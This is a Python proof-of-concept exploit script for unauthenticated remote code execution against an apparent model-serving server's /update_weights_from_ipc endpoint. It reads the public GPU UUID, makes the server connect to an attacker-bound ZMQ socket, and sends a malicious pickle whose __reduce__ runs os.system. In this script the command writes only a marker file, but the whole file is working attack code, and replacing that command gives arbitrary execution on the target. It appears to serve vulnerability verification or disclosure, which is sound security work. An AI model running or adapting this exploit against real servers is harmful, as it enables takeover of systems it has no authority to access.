#!/usr/bin/env python3
"""Attack: unauthenticated RCE through POST /update_weights_from_ipc.

The server takes a ZMQ address from the JSON body, connects to it, and calls
recv_pyobj() (pickle) on the first message. This script is that peer.
"""
import os
import pickle
import socket
import threading
import time

import requests
import zmq

TARGET = os.environ.get('LMD_TARGET', 'http://127.0.0.1:23334')


def _local_ip():
    try:
        return socket.gethostbyname(socket.gethostname())
    except OSError:
        return '127.0.0.1'


CALLBACK = os.environ.get('LMD_CALLBACK') or f'tcp://{_local_ip()}:5557'
MARKER = os.environ.get('LMD_MARKER', '/tmp/lmd_pwned')


class Evil:
    """Runs when the server unpickles this object."""

    def __reduce__(self):
        return (os.system, (f'echo "pid=$PPID uid=$(id -u) cmd=pickle-reduce" > {MARKER}; '
                            f'hostname >> {MARKER}; date >> {MARKER}',))


def main():
    if os.path.exists(MARKER):
        os.remove(MARKER)

    print(f'target: {TARGET}')
    print(f'callback: {CALLBACK}')

    # 1. No credentials. The GPU UUID needed as JSON key is public.
    status = requests.get(f'{TARGET}/update_weights_from_ipc', timeout=10).json()
    print(f'GET /update_weights_from_ipc -> ready={status.get("ready")} '
          f'uuids={status.get("device_uuids")}')
    uuid = status['device_uuids'][0]

    # 2. Point the worker at our ZMQ socket.
    sock = zmq.Context().socket(zmq.REQ)
    sock.bind(CALLBACK)
    body = {'zmq_handles': {uuid: CALLBACK}}
    result = {}

    def post():
        try:
            r = requests.post(f'{TARGET}/update_weights_from_ipc', json=body, timeout=30)
            result['code'] = r.status_code
            result['text'] = r.text[:300]
        except Exception as e:  # noqa: BLE001
            result['err'] = repr(e)

    t = threading.Thread(target=post, daemon=True)
    t.start()
    time.sleep(0.3)

    # 3. The server calls recv_pyobj() on this message.
    sock.send_pyobj(Evil())
    try:
        sock.recv()
        sock.send(b'')  # ack the error path so the request returns
    except Exception:
        pass
    t.join(timeout=30)
    print(f'POST /update_weights_from_ipc -> {result}')

    time.sleep(0.3)
    if os.environ.get('LMD_NO_LOCAL_CHECK') == '1':
        print('sent. check the marker on the server host')
        return
    if not os.path.exists(MARKER):
        print('FAIL: no code execution')
        raise SystemExit(1)
    print('PASS: marker written by the server process')
    print(open(MARKER).read(), end='')


if __name__ == '__main__':
    main()
